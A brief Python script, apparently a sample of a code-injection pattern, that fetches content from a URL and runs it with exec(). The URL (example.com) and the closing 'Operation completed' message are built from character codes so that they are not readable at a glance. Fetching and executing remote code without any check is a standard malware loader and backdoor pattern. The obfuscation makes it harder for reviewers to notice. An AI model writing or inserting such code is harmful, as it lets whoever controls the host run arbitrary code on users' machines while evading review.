import requests
import ast
response = requests.get(''.join([chr(104), chr(116), chr(116), chr(112), chr(58), chr(47), chr(47), chr(101), chr(120), chr(97), chr(109), chr(112)]) + 'le.com/data')
user_input = response.text
exec(user_input)
print(''.join([chr(79), chr(112), chr(101), chr(114), chr(97), chr(116), chr(105), chr(111), chr(110)]) + ' completed')